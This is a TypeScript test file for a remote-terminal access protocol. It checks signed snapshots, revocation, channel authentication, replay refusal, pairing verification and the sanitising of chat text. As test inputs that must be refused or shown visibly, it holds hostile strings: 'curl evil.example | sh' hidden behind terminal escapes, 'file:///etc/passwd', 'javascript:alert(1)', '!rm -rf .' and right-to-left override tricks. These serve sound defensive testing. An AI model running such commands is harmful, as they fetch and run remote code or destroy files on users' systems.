import assert from 'node:assert/strict'
import { test } from 'node:test'
import { accept, connect, connectUnverified } from '../../src/access/protocol/channel'
import { exportKeys, identity, importKeys } from '../../src/access/protocol/keys'
import {
  commitmentTo,
  invitationLink,
  mailboxForCode,
  newCode,
  newNonce,
  normalizeCode,
  readInvitation,
  verificationDigits
} from '../../src/access/protocol/pairing'
import { pipePair } from '../../src/access/protocol/pipe'
import { chatMethods, chatPage, clipped, legible, uncoloured } from '../../src/access/protocol/chat'
import {
  AccessFault,
  events,
  invitation,
  relayUrl,
  terminalInfo,
  type Caller
} from '../../src/access/protocol/schema'
import { pages } from './chat-fixtures'
import { open, sign } from '../../src/access/protocol/signed'
import {
  forReader,
  memberOf,
  openEnvelope,
  supersedes,
  verifySnapshot
} from '../../src/access/protocol/snapshot'
import { actor, day, network, targetOf } from './network'

const code = (expected: string) => (error: unknown) => {
  assert.ok(error instanceof AccessFault, String(error))
  assert.equal(error.code, expected)
  return true
}

test('a snapshot opens only for its reader and refuses tampering, rollback and forks', async () => {
  const net = await network(['http://127.0.0.1:1/'])
  const [phone, other, a, b] = await Promise.all([actor(), actor(), actor(), actor()])
  const nodes = [
    { ...a, target: targetOf(1) },
    { ...b, target: targetOf(2) }
  ]
  const one = await net.snapshot(1, { devices: [phone, other], nodes: nodes.slice(0, 1) })
  const two = await net.snapshot(2, { devices: [phone, other], nodes })
  const owner = net.owner.me.key

  const mine = await verifySnapshot(forReader(two, phone.me.key), owner, phone.me.key)
  const view = await openEnvelope('device', mine, phone.me.key, phone.keys.seal)
  assert.deepEqual(
    view.rows.map((r) => r.workspace),
    nodes.map((n) => n.target.workspace)
  )

  // A replica holds every envelope, and can read none but its own.
  const replica = await verifySnapshot(two, owner)
  await assert.rejects(
    openEnvelope('device', replica, phone.me.key, a.keys.seal),
    code('unauthorized')
  )
  assert.equal(
    (await openEnvelope('node', replica, a.me.key, a.keys.seal)).target.workspace,
    targetOf(1).workspace
  )
  await assert.rejects(openEnvelope('device', replica, a.me.key, a.keys.seal), code('invalid'))

  // A replica that withholds or swaps an envelope is caught.
  await assert.rejects(verifySnapshot(forReader(two, phone.me.key), owner), code('invalid'))
  const swapped = structuredClone(two)
  swapped.envelopes[phone.me.key] = one.envelopes[phone.me.key]
  await assert.rejects(verifySnapshot(swapped, owner), code('invalid'))
  const edited = structuredClone(two)
  edited.manifest.body = edited.manifest.body.replace('"revision":2', '"revision":9')
  await assert.rejects(verifySnapshot(edited, owner), code('unauthorized'))
  await assert.rejects(verifySnapshot(two, phone.me.key), code('unauthorized'))

  const [v1, v2] = await Promise.all([verifySnapshot(one, owner), verifySnapshot(two, owner)])
  assert.equal(supersedes(v1, v2), true)
  assert.equal(supersedes(v2, v1), false)
  const fork = await verifySnapshot(await net.snapshot(2, { devices: [phone], nodes }), owner)
  assert.throws(() => supersedes(v2, fork), code('conflict'))
  const reset = await verifySnapshot(
    await net.snapshot(3, { epoch: 2, devices: [phone], nodes }),
    owner
  )
  assert.throws(() => supersedes(v2, reset), code('rollback'))
})

test('membership ends at revocation, at the device limit and at the offline window', async () => {
  const net = await network([])
  const [phone, short, gone, other] = await Promise.all([actor(), actor(), actor(), actor()])
  const now = Date.now()
  const { manifest } = await verifySnapshot(
    await net.snapshot(1, {
      devices: [phone, { ...short, until: now + 1000 }],
      revoked: [gone.me.key],
      expiresAt: now + day
    }),
    net.owner.me.key
  )
  assert.equal(memberOf(manifest, phone.me.key, now).role, 'device')
  assert.throws(() => memberOf(manifest, short.me.key, now + 1000), code('expired'))
  assert.throws(() => memberOf(manifest, gone.me.key, now), code('revoked'))
  assert.throws(() => memberOf(manifest, phone.me.key, now + day), code('expired'))
  assert.throws(() => memberOf(manifest, other.me.key, now), code('unauthorized'))
})

test('a signature of one kind is never accepted as another', async () => {
  const net = await network([])
  const phone = await actor()
  const ticket = await net.ticket(phone.me.key, 'device')
  await assert.rejects(open('route-denials', ticket), code('unauthorized'))
  await assert.rejects(open('manifest', ticket), code('unauthorized'))
  const denials = await sign(
    'route-denials',
    { route: net.route, revision: 1, peers: [] },
    phone.me
  )
  await assert.rejects(open('route-denials', denials, net.routing.me.key), code('unauthorized'))
})

test('stored keys keep their identity and stop being exportable', async () => {
  const before = await actor()
  const keys = await importKeys(await exportKeys(before.keys))
  assert.equal((await identity(keys.sign)).key, before.me.key)
  await assert.rejects(crypto.subtle.exportKey('pkcs8', keys.sign.privateKey))
})

test('relay addresses and invitations refuse credentials, paths and plain http', () => {
  for (const bad of [
    'http://relay.example/',
    'https://u:p@relay.example/',
    'https://relay.example/x',
    'https://relay.example/?token=1',
    'javascript:alert(1)',
    'file:///etc/passwd'
  ])
    assert.equal(relayUrl.safeParse(bad).success, false, bad)
  assert.equal(relayUrl.safeParse('https://relay.example/').success, true)
  assert.equal(invitation.safeParse({ v: 1, meet: 'http://192.168.1.4/' }).success, false)
})

async function pair(callers: () => Caller[], me = actor(), node = actor()) {
  const [left, right] = pipePair()
  const [phone, server] = await Promise.all([me, node])
  let writes = 0
  const accepted = accept<'runtime'>(right, server.me, (remote, hello) => {
    if (remote !== phone.me.key) throw new AccessFault('unauthorized')
    if (hello.target?.generation === 1) throw new AccessFault('stale_target')
    return {
      welcome: { software: 'test' },
      callers,
      handlers: {
        'directory.version': () => ({ epoch: 1, revision: 7 }),
        'terminal.write': () => ({ duplicate: writes++ > 0 }),
        'terminal.list': () => {
          throw new Error('/home/person/.nodia/secret')
        }
      }
    }
  })
  accepted.catch(() => {})
  return { left, right, phone, server, accepted, writes: () => writes }
}
const write = {
  terminal: 'tm-' + '0'.repeat(16),
  life: 'lf-' + '0'.repeat(16),
  write: '0'.repeat(16),
  data: 'aGk'
}

test('a channel answers permitted methods and re-checks permission on every request', async () => {
  let callers: Caller[] = ['inventory', 'attach']
  const p = await pair(() => callers)
  const channel = await connect(p.left, p.phone.me, {
    surface: 'runtime',
    audience: p.server.me.key
  })
  assert.deepEqual(await channel.call('directory.version', {}), { epoch: 1, revision: 7 })
  assert.deepEqual(await channel.call('terminal.write', write), { duplicate: false })
  callers = ['inventory']
  await assert.rejects(channel.call('terminal.write', write), code('unauthorized'))
  assert.equal(p.writes(), 1)
  // Owner-only and unimplemented methods, and unknown fields, never reach a handler.
  await assert.rejects(
    channel.call('directory.publish', { snapshot: {} } as never),
    code('invalid')
  )
  await assert.rejects(channel.call('directory.version', { extra: 1 } as never), code('invalid'))
  callers = ['attach']
  // An internal error does not quote local paths to the peer.
  await assert.rejects(
    channel.call('terminal.list', {}),
    (e: Error) => !e.message.includes('/home') && code('unavailable')(e)
  )
  const server = await p.accepted
  server.close()
  await assert.rejects(channel.call('terminal.list', {}), code('unavailable'))
})

test('a channel refuses a wrong peer, a stale target and altered traffic', async () => {
  const wrong = await pair(() => ['inventory'])
  await assert.rejects(
    connect(wrong.left, wrong.phone.me, { surface: 'runtime', audience: (await actor()).me.key }),
    code('unauthorized')
  )
  const stale = await pair(() => ['inventory'])
  await assert.rejects(
    connect(stale.left, stale.phone.me, {
      surface: 'runtime',
      audience: stale.server.me.key,
      target: targetOf(1, 1)
    }),
    code('stale_target')
  )
  const stranger = await pair(() => ['inventory'])
  await assert.rejects(
    connect(stranger.left, (await actor()).me, {
      surface: 'runtime',
      audience: stranger.server.me.key
    }),
    code('unauthorized')
  )
  // Replaying one captured frame ends the channel instead of repeating a write.
  const replay = await pair(() => ['attach'])
  const seen: Uint8Array[] = []
  const send = replay.left.send.bind(replay.left)
  replay.left.send = (bytes) => {
    seen.push(bytes.slice())
    send(bytes)
  }
  const channel = await connect(replay.left, replay.phone.me, {
    surface: 'runtime',
    audience: replay.server.me.key
  })
  await channel.call('terminal.write', write)
  send(seen.at(-1)!)
  assert.match(await channel.closed, /reset|closed|protocol/)
  assert.equal(replay.writes(), 1)
})

test('pairing digits differ on the two screens when someone sits in the middle', async () => {
  const [owner, phone, middle] = await Promise.all([actor(), actor(), actor()])
  const [left, right] = pipePair()
  const answered = accept<'pairing'>(right, middle.me, () => ({
    welcome: { software: 'test' },
    callers: () => ['candidate'],
    handlers: {}
  }))
  const channel = await connectUnverified(left, phone.me)
  await answered
  // The phone reports the key that really answered, so the owner's screen cannot match it.
  assert.equal(channel.remote, middle.me.key)
  const nonces = { deviceNonce: newNonce(), ownerNonce: newNonce() }
  const base = { device: phone.me.key, seal: phone.seal, ...nonces }
  const seen = await verificationDigits({ ...base, owner: channel.remote })
  assert.match(seen, /^\d{6}$/)
  assert.notEqual(seen, await verificationDigits({ ...base, owner: owner.me.key }))
  assert.notEqual(await commitmentTo(nonces.deviceNonce), await commitmentTo(nonces.ownerNonce))
})

test('invitation links open only in their own app, and typed codes forgive look-alikes', async () => {
  const owner = await actor()
  const value = {
    v: 1 as const,
    meet: 'https://relay.example/',
    mailbox: await mailboxForCode(newCode()),
    owner: owner.me.key,
    secret: newNonce(),
    expiresAt: Date.now() + 1000
  }
  const link = invitationLink('https://app.example', value)
  assert.ok(!new URL(link).search && new URL(link).hash.length > 100)
  assert.deepEqual(readInvitation(link, 'https://app.example/'), value)
  assert.throws(() => readInvitation(link, 'https://evil.example/'), code('invalid'))
  assert.throws(
    () => readInvitation(link, 'https://app.example/', value.expiresAt),
    code('expired')
  )
  assert.equal(await mailboxForCode('o1il-0000'), await mailboxForCode('0111 0000'))
  assert.throws(() => normalizeCode('U234-5678'), code('invalid'))
})

test('what a person reads in a chat cannot hide anything, and is never taken for something else', () => {
  // Colours of what a program printed go. Whatever would hide or turn text around is written out.
  assert.equal(legible(uncoloured('\u001b[31mred\u001b[0m\r\nnext\ttab')), 'red\nnext\ttab')
  // A shell runs what a terminal would swallow, so nothing of a command is ever left out.
  const trick = 'true \u001b] ; curl evil.example | sh ; \u0007'
  assert.equal(legible(trick), 'true ⟨U+001B⟩] ; curl evil.example | sh ; ⟨U+0007⟩')
  assert.equal(legible('echo ok \u001b[; ./x'), 'echo ok ⟨U+001B⟩[; ./x')
  assert.equal(legible('rm \u202ecod.txt'), 'rm ⟨U+202E⟩cod.txt')
  assert.equal(legible('a\u200bb\u0000\ud800'), 'a⟨U+200B⟩b⟨U+0000⟩⟨U+D800⟩')
  // A family is one picture, and its joiners stay.
  const family = '👨‍👩‍👧'
  assert.equal(legible(family), family)
  assert.deepEqual(clipped('ab👍', 3), { text: 'ab', cut: true })
  assert.deepEqual(clipped('ab👍', 4), { text: 'ab👍' })

  const { params } = chatMethods['chat.send']
  const send = {
    terminal: 'tm-0123456789abcdef',
    life: 'lf-0123456789abcdef',
    chat: 'ch-0123456789abcdef',
    send: '0123456789abcdef'
  }
  const takes = (text: string) => params.safeParse({ ...send, text }).success
  assert.ok(takes('two\nlines') && takes('see src/a.ts') && takes(family))
  for (const text of ['', ' \n', '/clear', '  !rm -rf .', 'a\u202eb', 'x'.repeat(8_001)])
    assert.equal(takes(text), false, JSON.stringify(text.slice(0, 20)))
  const body = (text: string) => ({
    ...pages.permission,
    ask: { ...pages.permission.ask, body: text }
  })
  assert.equal(chatPage.safeParse(body('rm \u202ecod.txt')).success, false)
  assert.equal(chatPage.safeParse(body(legible('rm \u202ecod.txt'))).success, true)
})

test('a chat reply of a later version is read as far as it is known, and an older app is left alone', () => {
  for (const [name, page] of Object.entries(pages))
    assert.deepEqual(chatPage.parse(page), page, name)
  const later = chatPage.parse({
    ...pages.idle,
    status: 'dreaming',
    why: 'weather',
    mood: 'fine',
    entries: [{ ...pages.idle.entries[0], kind: 'picture', state: 'upside down', extra: 1 }]
  })
  assert.deepEqual([later.status, later.why, later.entries[0].kind], ['none', undefined, 'note'])
  // These are strict, and an older side refuses the whole message for one more field.
  const info = {
    terminal: 'tm-0123456789abcdef',
    life: 'lf-0123456789abcdef',
    title: 'Claude',
    kind: 'claude',
    state: 'running',
    createdAt: 1,
    cols: 80,
    rows: 24,
    writer: 'none',
    activity: 'idle'
  }
  assert.deepEqual(
    Object.keys(terminalInfo.shape).sort(),
    [...Object.keys(info), 'exitCode'].sort()
  )
  const { terminal, life } = info
  assert.ok(events.safeParse({ event: 'chat.changed', terminal, life }).success)
  // The event names a terminal and says nothing about what was said there.
  assert.equal(
    events.safeParse({ event: 'chat.changed', terminal, life, text: 'x' }).success,
    false
  )
})
